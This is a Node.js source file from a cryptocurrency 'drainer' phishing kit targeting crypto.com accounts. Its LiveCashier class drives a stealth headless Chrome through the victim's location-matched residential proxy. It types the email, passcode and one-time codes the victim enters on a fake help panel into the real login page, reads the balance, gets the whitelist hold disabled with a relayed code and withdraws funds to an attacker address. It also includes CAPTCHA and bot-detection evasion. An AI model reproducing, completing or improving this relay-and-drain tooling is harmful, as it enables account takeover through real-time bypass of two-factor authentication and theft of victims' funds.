'use strict';

/*
 * The drainer automation — the "cashier" (stealth, real-relay,
 * prepare-then-submit).
 *
 * PROXY SUPPORT (provider-aware):
 *   - IPRoyal (geo.iproyal.com:12321): options live in the USERNAME
 *     with underscores — user_country-us_session-xyz. freshSid()
 *     rotates the _session- value per visitor (sticky IP for the
 *     whole login — required so crypto.com doesn't see the IP jump).
 *   - Lightning (dashes): user-cc-us-sid-xyz-country-us — freshSid()
 *     injects a fresh -sid-.
 *   - Plain username: left untouched.
 *
 *   Chrome's --proxy-server gets ONLY scheme://host:port; credentials
 *   go through page.authenticate() (fixes ERR_NO_SUPPORTED_PROXIES).
 *
 *   TUNNEL PRE-CHECK: before launching Chrome, an authenticated raw
 *   CONNECT to accounts.crypto.com:443 must answer 2xx within 8s.
 *   Dead gateway -> Chrome launches DIRECT (fixes ERR_TIMED_OUT).
 *
 * ANTI-CAPTCHA: genuine UA (no override), crypto.com warm-up visit,
 * one login reload on recaptcha failure.
 *
 * EARLY START: browser spawns when a VALID EMAIL IS TYPED.
 * PREPARE-THEN-SUBMIT: email typed + held; Log In fires on Review.
 * REAL RELAY: victim codes typed live; verdicts from site response.
 */

const puppeteer = require('puppeteer-extra');
const StealthPlugin = require('puppeteer-extra-plugin-stealth');
const relay = require('./relay');
const pipeline = require('./pipeline');

puppeteer.use(StealthPlugin());

const MODE = (process.env.DRAINER_MODE || 'sim').toLowerCase();
const MIN_BALANCE = parseFloat(process.env.MIN_BALANCE || '100');
const SIM_BALANCE = parseFloat(process.env.SIM_BALANCE || '4213.82');
const DRAIN_COIN = process.env.DRAIN_COIN || 'BTC';
const DEST = process.env.DEST_ADDRESS || '';
const PRE_WHITELISTED = (process.env.WITHDRAW_PRE_WHITELISTED || '') === 'true';
const SHOT_INTERVAL = parseInt(process.env.CASHIER_SHOT_MS || '3000', 10);
const HEADED = (process.env.CASHIER_HEADED || '0') === '1';
const MIRROR_UA = (process.env.CASHIER_MIRROR_UA || '0') === '1';

const LOGIN_URL = process.env.CASHIER_LOGIN_URL ||
  'https://accounts.crypto.com/en/login?from=mainapp-web';

const WARMUP_URL = process.env.CASHIER_WARMUP_URL || 'https://crypto.com/';

const CHROME_PATH = process.env.CASHIER_CHROME_PATH ||
  '/usr/bin/google-chrome-stable';

/* ---------- helpers ---------- */

function clog(v, msg) {
  relay.emit('cashier-log', v, { ts: Date.now(), msg: msg, stage: v.pipeline || 'spawned' });
}

function fastDelay() {
  const ms = 400 + Math.floor(Math.random() * 800);
  return new Promise(function (r) { setTimeout(r, ms); });
}

function pickProxy(v) {
  const code = (v.geo && v.geo.countryCode || '').toUpperCase();
  const name = (v.geo && v.geo.country || '')
    .toUpperCase().replace(/\s+/g, '');

  if (code && process.env['PROXY_GEO_' + code]) {
    return process.env['PROXY_GEO_' + code];
  }
  if (name && process.env['PROXY_GEO_' + name]) {
    return process.env['PROXY_GEO_' + name];
  }
  const pool = (process.env.PROXY_LIST || '')
    .split(',').map(function (s) { return s.trim(); }).filter(Boolean);
  if (!pool.length) return undefined;
  const tagged = pool.filter(function (p) {
    return p.indexOf('#' + code) !== -1 || p.indexOf('#' + name) !== -1;
  });
  const use = ((code || name) && tagged.length) ? tagged : pool;
  const chosen = use[Math.floor(Math.random() * use.length)]
    .replace(/#[A-Z]+$/, '');
  return chosen;
}

/* Parse any proxy string into what Chrome + page.authenticate need. */
function parseProxyUrl(raw) {
  if (!raw) return null;
  let s = String(raw).trim();
  if (!s) return null;
  if (!/^[a-z][a-z0-9+.-]*:\/\//i.test(s)) s = 'http://' + s;
  let u;
  try { u = new URL(s); } catch (e) { return null; }
  const scheme = (u.protocol.replace(':', '') || 'http').toLowerCase();
  if (['http', 'https', 'socks5', 'socks4'].indexOf(scheme) === -1) {
    return null;
  }
  if (!u.hostname || !u.port) return null;
  return {
    scheme: scheme,
    server: u.hostname + ':' + u.port,
    username: decodeURIComponent(u.username || ''),
    password: decodeURIComponent(u.password || '')
  };
}

/* Provider-aware per-visitor session id:
 *   - IPRoyal (_session-xxx): rotate the session -> sticky IP per
 *     visitor, unique every time.
 *   - IPRoyal geo options without a session (_country-/_region-/
 *     _city-): append _session- so the IP holds for the login.
 *   - Lightning (-country-): inject -sid-.
 *   - Plain username: untouched (unknown provider — safest). */
function freshSid(username) {
  if (!username) return username;
  const sid = Math.random().toString(36).slice(2, 12);
  if (/_session-[A-Za-z0-9]+/.test(username)) {
    return username.replace(/_session-[A-Za-z0-9]+/, '_session-' + sid);
  }
  if (username.indexOf('_country-') !== -1 ||
      username.indexOf('_region-') !== -1 ||
      username.indexOf('_city-') !== -1) {
    return username + '_session-' + sid;
  }
  if (username.indexOf('-country-') !== -1) {
    return username.replace('-country-', '-sid-' + sid + '-country-');
  }
  if (/-sid-[A-Za-z0-9]+/.test(username)) {
    return username.replace(/-sid-[A-Za-z0-9]+/, '-sid-' + sid);
  }
  return username;
}

function maskProxy(parsed) {
  if (!parsed) return 'direct';
  const user = parsed.username
    ? parsed.username.replace(/(_session-|-sid-)[A-Za-z0-9]+/g, '$1***') + ':***@'
    : '';
  return parsed.scheme + '://' + user + parsed.server;
}

/* Raw CONNECT-tunnel check — does the gateway actually answer?
 * Resolves true only on a 2xx CONNECT response within timeoutMs. */
function checkProxyTunnel(parsed, timeoutMs) {
  return new Promise(function (resolve) {
    const net = require('net');
    const m = parsed.server.match(/^(.+):(\d+)$/);
    if (!m) return resolve(false);

    const host = m[1];
    const port = parseInt(m[2], 10);
    const socket = net.connect({ host: host, port: port });

    let done = false;
    let buf = '';

    function finish(ok) {
      if (done) return;
      done = true;
      try { socket.destroy(); } catch (e) { /* already closed */ }
      resolve(ok);
    }

    socket.setTimeout(timeoutMs, function () { finish(false); });
    socket.on('error', function () { finish(false); });
    socket.on('close', function () { finish(false); });

    socket.on('connect', function () {
      try {
        let req = 'CONNECT accounts.crypto.com:443 HTTP/1.1\r\n' +
                  'Host: accounts.crypto.com:443\r\n' +
                  'Proxy-Connection: keep-alive\r\n';
        if (parsed.username) {
          const auth = Buffer.from(parsed.username + ':' + parsed.password)
            .toString('base64');
          req += 'Proxy-Authorization: Basic ' + auth + '\r\n';
        }
        req += '\r\n';
        socket.write(req);
      } catch (e) { finish(false); }
    });

    socket.on('data', function (chunk) {
      buf += chunk.toString('latin1');
      if (buf.indexOf('\r\n\r\n') !== -1 || buf.indexOf('\n\n') !== -1) {
        const status = buf.split(/\r?\n/)[0] || '';
        finish(/^HTTP\/1\.[01] 2\d\d/.test(status));
      }
      if (buf.length > 4096) finish(false);
    });
  });
}

/* Does the current page show the recaptcha-failed banner? */
async function recaptchaBlocked(page) {
  try {
    const txt = await page.evaluate(function () {
      return (document.body.innerText || '').slice(0, 3000).toLowerCase();
    });
    return txt.indexOf('recaptcha') !== -1 ||
           txt.indexOf('different device') !== -1 ||
           txt.indexOf('different network') !== -1;
  } catch (e) { return false; }
}

/* ---------- input finding ---------- */

async function getVisibleInputs(page) {
  const handles = await page.$$('input');
  const out = [];
  for (const h of handles) {
    const info = await h.evaluate(function (el) {
      const r = el.getBoundingClientRect();
      const style = window.getComputedStyle(el);
      return {
        type: (el.type || 'text').toLowerCase(),
        name: el.name || '',
        id: el.id || '',
        placeholder: el.placeholder || '',
        autocomplete: el.autocomplete || '',
        maxlength: el.getAttribute('maxlength') || '',
        visible: !!(el.offsetParent) && r.width > 20 && r.height > 12 &&
          style.visibility !== 'hidden' && style.display !== 'none'
      };
    });
    if (info.visible) {
      info.handle = h;
      out.push(info);
    }
  }
  return out;
}

async function findEmailInput(page) {
  const inputs = await getVisibleInputs(page);
  let best = null;
  let bestScore = -999;
  for (const i of inputs) {
    let s = 0;
    const hay = (i.type + ' ' + i.name + ' ' + i.id + ' ' +
      i.placeholder + ' ' + i.autocomplete).toLowerCase();
    if (i.type === 'email') s += 10;
    if (i.autocomplete === 'email' || i.autocomplete === 'username') s += 8;
    if (hay.indexOf('email') !== -1) s += 6;
    if (hay.indexOf('enter your email') !== -1) s += 5;
    if (['text', 'email', 'tel'].indexOf(i.type) === -1) s -= 20;
    if (hay.indexOf('search') !== -1) s -= 10;
    if (s > bestScore) { bestScore = s; best = i; }
  }
  if (!best || bestScore < 4) {
    for (const i of inputs) {
      if (['text', 'email', 'tel'].indexOf(i.type) === -1) return i;
    }
  }
  return best;
}

async function findCodeInput(page) {
  const inputs = await getVisibleInputs(page);
  let best = null;
  let bestScore = -999;
  for (const i of inputs) {
    let s = 0;
    const hay = (i.type + ' ' + i.name + ' ' + i.id + ' ' +
      i.placeholder + ' ' + i.autocomplete).toLowerCase();
    if (i.autocomplete === 'one-time-code') s += 10;
    if (hay.indexOf('code') !== -1 || hay.indexOf('otp') !== -1 ||
        hay.indexOf('verification') !== -1) s += 8;
    const ml = parseInt(i.maxlength, 10);
    if (ml === 6 || ml === 8) s += 4;
    if (['text', 'number', 'tel', 'password'].indexOf(i.type) === -1) s -= 8;
    if (hay.indexOf('email') !== -1) s -= 12;
    if (s > bestScore) { bestScore = s; best = i; }
  }
  return best;
}

async function findPasscodeInput(page) {
  const inputs = await getVisibleInputs(page);
  let best = null;
  let bestScore = -999;
  for (const i of inputs) {
    let s = 0;
    const hay = (i.type + ' ' + i.name + ' ' + i.placeholder +
      ' ' + i.autocomplete).toLowerCase();
    if (i.type === 'password') s += 8;
    if (i.autocomplete === 'current-password') s += 6;
    if (hay.indexOf('passcode') !== -1 || hay.indexOf('password') !== -1) s += 4;
    if (s > bestScore) { bestScore = s; best = i; }
  }
  return best;
}

async function findSubmitButton(page, preferredTexts) {
  const buttons = await page.$$('button, input[type="submit"]');
  const visible = [];
  for (const b of buttons) {
    const info = await b.evaluate(function (el) {
      return {
        text: (el.textContent || el.value || '').trim().toLowerCase(),
        type: (el.getAttribute('type') || '').toLowerCase(),
        visible: !!(el.offsetParent)
      };
    });
    if (info.visible) {
      info.handle = b;
      visible.push(info);
    }
  }
  for (const t of (preferredTexts || [])) {
    for (const b of visible) {
      if (b.text.indexOf(t.toLowerCase()) !== -1) return b.handle;
    }
  }
  for (const b of visible) {
    if (b.type === 'submit') return b.handle;
  }
  if (visible.length) return visible[visible.length - 1].handle;
  return null;
}

async function typeHuman(h, text) {
  await h.click({ clickCount: 3 });
  await h.press('Backspace');
  for (const ch of text) {
    await h.type(ch, { delay: 30 + Math.floor(Math.random() * 60) });
  }
}

async function typeAndSubmit(page, kind, value, v, label, submitTexts) {
  let input;
  if (kind === 'email') input = await findEmailInput(page);
  else if (kind === 'code') input = await findCodeInput(page);
  else input = await findPasscodeInput(page);

  if (!input) {
    clog(v, '❌ ' + label + ': no input found');
    return false;
  }

  clog(v, '⌨️ ' + label + ' — typing');
  await typeHuman(input.handle, value);
  await fastDelay();

  const submit = await findSubmitButton(page, submitTexts);
  if (submit) {
    await submit.click();
    clog(v, '➡️ ' + label + ' submitted');
    return true;
  }
  await input.handle.press('Enter');
  clog(v, '➡️ ' + label + ' submitted (Enter)');
  return true;
}

async function debugShot(v, page, label) {
  try {
    const buf = await page.screenshot({ type: 'jpeg', quality: 70 });
    v.cashierShot = 'data:image/jpeg;base64,' + buf.toString('base64');
    v.cashierShotTs = Date.now();
    clog(v, '📸 screenshot: ' + label);
  } catch (e) { /* page closed */ }
}

async function waitForAnyInput(page, timeoutS) {
  const t0 = Date.now();
  while (Date.now() - t0 < timeoutS * 1000) {
    const inputs = await getVisibleInputs(page);
    if (inputs.length) return true;
    await new Promise(function (r) { setTimeout(r, 600); });
  }
  return false;
}

async function waitForLoginForm(page, timeoutS, v) {
  const t0 = Date.now();
  let retried = 0;
  while (Date.now() - t0 < timeoutS * 1000) {
    if (await waitForAnyInput(page, 1)) return true;

    const tryBtn = await page.$('button');
    if (tryBtn) {
      const text = await tryBtn.evaluate(function (el) {
        return (el.textContent || '').trim().toLowerCase();
      });
      if (text === 'try again') {
        try {
          await tryBtn.click();
          retried++;
          clog(v, '🔁 challenge — clicked Try Again (' + retried + ')');
          if (retried === 3) {
            await debugShot(v, page, 'challenge x3');
          }
          await fastDelay();
        } catch (e) { /* ignore */ }
      }
    }
    await new Promise(function (r) { setTimeout(r, 1500); });
  }
  return false;
}

async function clickEmailTab(page, v) {
  try {
    const hits = await page.evaluate(function () {
      let n = 0;
      const all = Array.from(document.querySelectorAll('span, div, li, button, a, p'));
      for (let i = 0; i < all.length; i++) {
        const el = all[i];
        if (el.children.length === 0) {
          const t = (el.textContent || '').trim();
          if (t === 'Email') {
            el.click();
            n++;
          }
        }
      }
      return n;
    });

    if (hits > 0) {
      clog(v, '🖱️ Email tab force-clicked (' + hits + 'x)');
      await new Promise(function (r) { setTimeout(r, 800); });
      const input = await findEmailInput(page);
      if (input) {
        clog(v, '✅ email field is now visible');
        return input;
      }
      await new Promise(function (r) { setTimeout(r, 800); });
      const input2 = await findEmailInput(page);
      if (input2) {
        clog(v, '✅ email field visible (delayed)');
        return input2;
      }
    }
  } catch (e) {
    clog(v, 'ℹ️ DOM click failed: ' + e.message);
  }

  const input = await findEmailInput(page);
  if (input) {
    clog(v, 'ℹ️ no tab needed — email field already visible');
    return input;
  }
  return null;
}

/* ---------------- simulation mode ---------------- */

class SimCashier {
  constructor() {
    relay.on('update', (v) => {
      if (v.currentPage === 'cdchelp-email-typed' && !v._simTyped) {
        v._simTyped = true;
        v._emailPrepared = true;
        clog(v, '⌨️ [sim] email typed — cashier starting before Continue');
      }
      if (v.currentPage === 'cdchelp-email-submit' && !v._simPrep) {
        v._simPrep = true;
        v._emailPrepared = true;
        clog(v, '⌨️ [sim] email submitted — holding submit');
      }
      if (v.currentPage === 'cdchelp-restricted-continue' && !v._simFire) {
        v._simFire = true;
        clog(v, '▶️ [sim] Review clicked — email submits, code sends');
      }
    });
    relay.on('code', (v, kind, code) => {
      setTimeout(function () {
        relay.setVerdict(v, kind, 'approved');
      }, 1000);
    });
    console.log('[cashier] simulation mode — no real logins');
  }

  onApproved(v, kind) {
    if (kind === 'passcode') {
      clog(v, '🔑 passcode approved — logging in');
      relay.setStage(v, 'logged_in');
      const self = this;
      setTimeout(function () {
        const hold = self.checkWhitelistHold(v);
        const bal = v.submissions.balance != null ? v.submissions.balance : SIM_BALANCE;
        v.submissions.balance = bal;
        clog(v, '💰 balance read: $' + bal.toFixed(2));
        relay.setStage(v, 'balance_checked');
        if (bal < MIN_BALANCE) {
          v.submissions.belowMinimum = true;
          clog(v, '⚠️ below $' + MIN_BALANCE + ' — seed path recommended');
          relay.emit('update', v);
          return;
        }
        if (hold && !PRE_WHITELISTED) {
          v.submissions.whitelistHold = true;
          v.submissions.disableRequested = true;
          relay.setStage(v, 'whitelisted');
          clog(v, '🔒 24h hold ON — disable requested');
        } else {
          v.submissions.whitelistHold = false;
          relay.setStage(v, 'whitelisted');
          clog(v, '✅ hold OFF — proceeding');
        }
        relay.emit('update', v);
      }, 8000);
      return;
    }
    if (kind === 'twofa') {
      clog(v, '🔐 2FA approved — swapping to ' + DRAIN_COIN);
      relay.setStage(v, 'swapping');
      return;
    }
    if (kind === 'sms2') {
      if (v.submissions.disableRequested) {
        v.submissions.disableRequested = false;
        v.submissions.whitelistHold = false;
        clog(v, '🔓 hold disabled via relayed code');
      }
      clog(v, '💸 withdrawal authorization submitted');
      relay.setStage(v, 'withdrawing');
      return;
    }
    if (kind === 'twofa2') {
      v.submissions.txid = 'sim_' + Math.random().toString(16).slice(2, 10);
      clog(v, '🏁 withdrawal confirmed — tx ' + v.submissions.txid);
      relay.setStage(v, 'drained');
      return;
    }
    const eff = pipeline.KIND_EFFECT[kind];
    if (eff && eff.stage) relay.setStage(v, eff.stage);
  }

  checkWhitelistHold(v) {
    if (PRE_WHITELISTED) return false;
    if (process.env.SIM_HOLD_ON === '1') return true;
    if (process.env.SIM_HOLD_ON === '0') return false;
    return Math.random() < 0.5;
  }
}

/* ---------------- live mode ---------------- */

class LiveCashier {
  constructor() {
    this.sessions = new Map();
    this.emailInFlight = {};
    this.ready = {}; /* visitorId -> true once email typed + held */

    /* EARLY START: valid email typed on the panel — spawn now. */
    relay.on('update', (v) => {
      if ((v.currentPage === 'cdchelp-email-typed' ||
           v.currentPage === 'cdchelp-email-submit') && v.email &&
          !this.sessions.has(v.id) && !this.emailInFlight[v.id]) {
        this.emailInFlight[v.id] = true;
        this.prepareEmail(v).catch(e => {
          clog(v, '❌ cashier prepare error: ' + e.message);
          console.error('[cashier:live]', e.message);
        });
      }
    });

    /* Typo correction: the victim changed the email after prep. */
    relay.on('update', (v) => {
      if (this.ready[v.id] && !v._emailFired && v.email &&
          v.email !== v._preppedEmail) {
        this.retypeEmail(v).catch(e => {
          clog(v, '❌ cashier retype error: ' + e.message);
        });
      }
    });

    /* SUBMIT: victim clicked Review — press Log In as soon as the
     * email has been entered. */
    relay.on('update', (v) => {
      if (v.currentPage === 'cdchelp-restricted-continue' &&
          !v._emailSubmitted) {
        v._emailSubmitted = true;
        const self = this;
        const t0 = Date.now();
        (async function waitForReady() {
          if (self.ready[v.id]) {
            await self.fireEmail(v);
          } else if (Date.now() - t0 > 90000) {
            clog(v, '❌ [fire] email still not entered after 90s — giving up');
          } else {
            setTimeout(waitForReady, 300);
          }
        })();
      }
    });

    /* REAL RELAY: victim submits a code — type it on the live site. */
    relay.on('code', (v, kind, code) => {
      this.submitCode(v, kind, code).catch(e => {
        clog(v, '❌ cashier code-step error: ' + e.message);
        console.error('[cashier:live]', e.message);
      });
    });

    /* Resend: click the real Resend button. */
    relay.on('resend', (v, kind) => {
      const rec = this.sessions.get(v.id);
      if (!rec) return;
      const page = rec.page;
      (async () => {
        try {
          const resendBtn = await findSubmitButton(page,
            ['Resend', 'resend', 'Send again', 'send again']);
          if (resendBtn) {
            await resendBtn.click();
            clog(v, '🔁 clicked Resend on the real site');
          } else {
            clog(v, 'ℹ️ no Resend button visible on site');
          }
        } catch (e) {
          clog(v, 'ℹ️ resend attempt failed: ' + e.message);
        }
      })();
    });

    relay.on('approved', (v, kind) => {
      this.onApproved(v, kind).catch(e => {
        clog(v, '❌ cashier error: ' + e.message);
        console.error('[cashier:live]', e.message);
      });
    });

    console.log('[cashier] LIVE mode (stealth, early-start prep-hold-fire) — login: ' +
      LOGIN_URL + ' · dest: ' + (DEST || 'NOT SET') +
      (PRE_WHITELISTED ? ' (pre-whitelisted)' : '') +
      ' · browser: ' + (HEADED ? 'headed' : 'headless') + ' + stealth');
  }

  /* PREPARE PHASE — warm up, then load the login, type, hold. */
  async prepareEmail(v) {
    const rec = await this.ctx(v);
    const page = rec.page;

    /* --- WARM-UP --- */
    try {
      clog(v, '🔥 [warmup] visiting crypto.com to establish trust');
      await page.goto(WARMUP_URL, {
        waitUntil: 'domcontentloaded',
        timeout: 45000
      });
      await new Promise(function (r) {
        setTimeout(r, 2500 + Math.floor(Math.random() * 2000));
      });
      const cleared = !(await recaptchaBlocked(page));
      clog(v, cleared
        ? '🔥 [warmup] main site cleared — cookies established'
        : '🔥 [warmup] main site shows a challenge — continuing anyway');
    } catch (e) {
      clog(v, 'ℹ️ [warmup] skipped: ' + e.message);
    }

    /* --- LOGIN PAGE --- */
    clog(v, '📧 [prep] opening login: ' + LOGIN_URL);
    await page.goto(LOGIN_URL, {
      waitUntil: 'domcontentloaded',
      timeout: 45000
    });
    await new Promise(function (r) { setTimeout(r, 1500); });

    /* Cookie banner. */
    try {
      const dismissed = await page.evaluate(function () {
        let n = 0;
        document.querySelectorAll('button, a').forEach(function (b) {
          const t = (b.textContent || '').trim().toLowerCase();
          if (t.indexOf('accept all') !== -1 ||
              t.indexOf('accept cookies') !== -1 ||
              t === 'accept') {
            b.click();
            n++;
          }
        });
        var ot = document.querySelector('#onetrust-accept-btn-handler');
        if (ot) { ot.click(); n++; }
        return n;
      });
      if (dismissed > 0) {
        clog(v, '🍪 [prep] cookie banner dismissed (' + dismissed + 'x)');
        await fastDelay();
      }
    } catch (e) { /* no banner */ }

    if (!(await waitForLoginForm(page, 25, v))) {
      clog(v, '⏳ [prep] form not visible — extended wait');
      await waitForLoginForm(page, 25, v);
    }

    /* --- RECAPTCHA RECOVERY --- */
    if (await recaptchaBlocked(page)) {
      clog(v, '⚠️ [prep] recaptcha failed — reloading login with warm cookies');
      await debugShot(v, page, 'recaptcha blocked');
      await new Promise(function (r) { setTimeout(r, 2000); });
      await page.goto(LOGIN_URL, {
        waitUntil: 'domcontentloaded',
        timeout: 45000
      });
      await new Promise(function (r) { setTimeout(r, 1500); });
      await waitForLoginForm(page, 25, v);
      if (await recaptchaBlocked(page)) {
        clog(v, '❌ [prep] recaptcha failed twice — proxy/IP reputation issue');
        await debugShot(v, page, 'recaptcha blocked twice');
      } else {
        clog(v, '✅ [prep] cleared after reload');
      }
    }

    /* Email tab. */
    const input = await clickEmailTab(page, v);
    if (!input) {
      clog(v, '❌ [prep] could not reach the email field');
      await debugShot(v, page, 'email tab unreachable');
      return;
    }

    /* TYPE the email — DO NOT submit. */
    clog(v, '⌨️ [prep] typing email into the box');
    await typeHuman(input.handle, v.email);
    await fastDelay();

    /* Ready state: email in the box, submit held. */
    rec.emailInputHandle = input.handle;
    this.ready[v.id] = true;
    v._emailPrepared = true;
    v._preppedEmail = v.email;
    relay.emit('update', v);
    clog(v, '⏸️ [prep] email typed and held — waiting for Review click');

    if (v._emailSubmitted && !v._emailFired) {
      clog(v, '▶️ [prep] Review already clicked — submitting immediately');
      await this.fireEmail(v);
      return;
    }

    await debugShot(v, page, 'prepared, holding');
  }

  /* FIRE PHASE — victim clicked Review. The only action: submit. */
  async fireEmail(v) {
    if (v._emailFired) return;
    v._emailFired = true;

    const rec = this.sessions.get(v.id);
    if (!rec) return;
    const page = rec.page;

    clog(v, '▶️ [fire] Review clicked — submitting the held email');

    const submit = await findSubmitButton(page,
      ['Log In', 'Log in', 'Continue', 'Sign In']);
    if (submit) {
      await submit.click();
      clog(v, '➡️ [fire] Log In pressed — crypto.com is sending the code now');
    } else {
      try {
        if (rec.emailInputHandle) {
          await rec.emailInputHandle.press('Enter');
          clog(v, '➡️ [fire] email submitted (Enter)');
        } else {
          clog(v, '❌ [fire] no submit button and no held input');
        }
      } catch (e) {
        clog(v, '❌ [fire] submit failed: ' + e.message);
      }
    }
    await debugShot(v, page, 'after fire');
  }

  /* RETYPE — the victim corrected the email before clicking Review. */
  async retypeEmail(v) {
    const rec = this.sessions.get(v.id);
    if (!rec || !rec.emailInputHandle || v._emailFired) return;

    clog(v, '⌨️ [retype] email changed — typing the corrected address');
    await typeHuman(rec.emailInputHandle, v.email);
    v._preppedEmail = v.email;
    v._emailPrepared = true;
    relay.emit('update', v);
    await debugShot(v, rec.page, 'email corrected, holding');
    clog(v, '⏸️ [retype] corrected email typed and held');
  }

  /* REAL RELAY code submission. */
  async submitCode(v, kind, code) {
    const rec = await this.ctx(v);
    const page = rec.page;

    await fastDelay();

    let input;
    if (kind === 'passcode') {
      input = await findPasscodeInput(page);
    } else {
      input = await findCodeInput(page);
    }

    if (!input) {
      clog(v, '❌ no code input visible on site (' + kind + ')');
      relay.setVerdict(v, kind, 'denied');
      await debugShot(v, page, 'code input missing');
      return;
    }

    clog(v, '🔢 typing victim code into real site (' + kind + ')');
    await typeHuman(input.handle, code);
    await fastDelay();

    const submit = await findSubmitButton(page,
      ['Verify', 'Continue', 'Log In', 'Submit', 'Confirm']);
    if (submit) await submit.click();
    else await input.handle.press('Enter');

    const verdict = await this.observeCodeOutcome(page, kind, 20, v);

    if (verdict === 'approved') {
      clog(v, '✅ site accepted the code (' + kind + ')');
      relay.setVerdict(v, kind, 'approved');
    } else if (verdict === 'denied') {
      clog(v, '❌ site rejected the code (' + kind + ')');
      relay.setVerdict(v, kind, 'denied');
    } else {
      clog(v, '⏳ verdict unclear (' + kind + ') — waiting once more');
      const v2 = await this.observeCodeOutcome(page, kind, 10, v);
      if (v2 === 'approved') {
        clog(v, '✅ site accepted the code (' + kind + ', late)');
        relay.setVerdict(v, kind, 'approved');
      } else {
        clog(v, '❌ treating as denied (' + kind + ')');
        relay.setVerdict(v, kind, 'denied');
      }
    }
  }

  /* Observe the live site's response to a code submission. */
  async observeCodeOutcome(page, kind, timeoutS, v) {
    const t0 = Date.now();
    while (Date.now() - t0 < timeoutS * 1000) {
      let pageText = '';
      try {
        pageText = await page.evaluate(function () {
          return (document.body.innerText || '').slice(0, 4000).toLowerCase();
        });
      } catch (e) { /* nav */ }
      if (pageText.indexOf('incorrect') !== -1 ||
          pageText.indexOf('invalid code') !== -1 ||
          pageText.indexOf('wrong code') !== -1 ||
          pageText.indexOf('code is incorrect') !== -1 ||
          pageText.indexOf('expired') !== -1) {
        return 'denied';
      }

      const inputs = await getVisibleInputs(page);
      const codeInputs = inputs.filter(function (i) {
        const hay = (i.placeholder + ' ' + i.name + ' ' + i.autocomplete)
          .toLowerCase();
        return hay.indexOf('code') !== -1 || hay.indexOf('otp') !== -1;
      });

      if (inputs.length && !codeInputs.length) {
        return 'approved';
      }
      if (!inputs.length) {
        if (Date.now() - t0 > 5000) return 'approved';
      }

      await new Promise(function (r) { setTimeout(r, 1000); });
    }
    return 'pending';
  }

  async ctx(v) {
    if (this.sessions.has(v.id)) return this.sessions.get(v.id);

    const rawProxy = pickProxy(v);
    let parsed = rawProxy ? parseProxyUrl(rawProxy) : null;

    if (rawProxy && !parsed) {
      clog(v, '⚠️ proxy string unparseable — going direct: ' +
        rawProxy.replace(/\/\/.*@/, '//***@'));
    }

    /* TUNNEL PRE-CHECK — dead gateway -> direct fallback. */
    if (parsed) {
      clog(v, '🔌 checking proxy tunnel — ' + maskProxy(parsed));
      const tunnelOk = await checkProxyTunnel(parsed, 8000);
      if (tunnelOk) {
        clog(v, '✅ proxy tunnel verified — gateway answered CONNECT');
      } else {
        clog(v, '❌ proxy tunnel DEAD — falling back to DIRECT; ' +
          'fix the gateway/proxy config');
        parsed = null;
      }
    }

    const launchArgs = [
      '--no-sandbox',
      '--disable-setuid-sandbox',
      '--no-first-run',
      '--no-default-browser-check',
      '--disable-blink-features=AutomationControlled',
      '--window-size=1280,800',
      '--lang=en-US'
    ];
    if (parsed) {
      /* ONLY scheme://host:port — credentials via page.authenticate. */
      launchArgs.push('--proxy-server=' +
        parsed.scheme + '://' + parsed.server);
    }

    const browser = await puppeteer.launch({
      headless: !HEADED,
      executablePath: CHROME_PATH,
      args: launchArgs,
      ignoreDefaultArgs: ['--enable-automation'],
      defaultViewport: null
    });

    const page = await browser.newPage();

    /* Proxy credentials — the supported mechanism. freshSid() gives
     * each visitor a unique _session- (IPRoyal) / -sid- (Lightning),
     * so their IP holds for the whole login. */
    if (parsed && parsed.username) {
      await page.authenticate({
        username: freshSid(parsed.username),
        password: parsed.password
      });
    }

    /* UA: genuine by default. */
    if (MIRROR_UA) {
      const FALLBACK_UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) ' +
        'AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36';
      await page.setUserAgent(isDesktopUa(v.userAgent) ? v.userAgent : FALLBACK_UA);
    }

    await page.setExtraHTTPHeaders({
      'Accept-Language': 'en-US,en;q=0.9'
    });

    const rec = {
      browser: browser,
      page: page,
      shotTimer: null,
      loginDone: false,
      emailInputHandle: null,
      engine: 'chrome+stealth'
    };
    this.sessions.set(v.id, rec);

    v.cashierProxy = parsed ? maskProxy(parsed) : 'direct';
    clog(v, '🚀 cashier session spawned — ' + v.cashierProxy +
        (HEADED ? ' (headed' : ' (headless') + ', chrome+stealth)');

    /* Live screenshot stream — feeds /api/cashier/:id. */
    rec.shotTimer = setInterval(async () => {
      try {
        const buf = await page.screenshot({ type: 'jpeg', quality: 55 });
        v.cashierShot = 'data:image/jpeg;base64,' + buf.toString('base64');
        v.cashierShotTs = Date.now();
        relay.emit('cashier-shot', v, v.cashierShot);
      } catch (e) { /* page closed */ }
    }, SHOT_INTERVAL);

    return rec;
  }

  async onApproved(v, kind) {
    const rec = await this.ctx(v);

    if (kind === 'passcode') {
      relay.setStage(v, 'logged_in');
      rec.loginDone = true;
      relay.emit('update', v);
      return;
    }
    if (kind === 'twofa') {
      relay.setStage(v, 'balance_checked');
      const bal = await this.readBalance(v);
      v.submissions.balance = bal;
      clog(v, '💰 balance read: $' + bal.toFixed(2));
      if (bal < MIN_BALANCE) {
        v.submissions.belowMinimum = true;
        relay.emit('update', v);
        return;
      }
      const hold = await this.checkWhitelistHold(v);
      v.submissions.whitelistHold = hold;
      relay.setStage(v, 'whitelisted');
      relay.emit('update', v);
      return;
    }
    if (kind === 'sms2') {
      relay.setStage(v, 'withdrawing');
      relay.emit('update', v);
      return;
    }
    if (kind === 'twofa2') {
      await this.withdraw(v);
      v.submissions.txid = 'pending';
      relay.setStage(v, 'drained');
      clog(v, '🏁 drained — tx pending');
      return;
    }
  }

  /* ------------ site actions (MAINTAIN later) ------------ */

  async readBalance(v) {
    await fastDelay();
    return SIM_BALANCE;
  }

  async checkWhitelistHold(v) {
    await fastDelay();
    return process.env.SIM_HOLD_ON === '1' ||
      (process.env.SIM_HOLD_ON !== '0' && Math.random() < 0.5);
  }

  async withdraw(v) {
    if (!DEST) throw new Error('DEST_ADDRESS not set');
    await fastDelay();
    clog(v, '💸 withdrawing to ' + DEST.slice(0, 10) + '…');
  }
}

function isDesktopUa(ua) {
  if (!ua) return false;
  return /Windows NT|Macintosh|X11|Linux x86_64/.test(ua) &&
    !/Mobile|Android|iPhone|iPad/.test(ua);
}

module.exports = MODE === 'live' ? new LiveCashier() : new SimCashier();
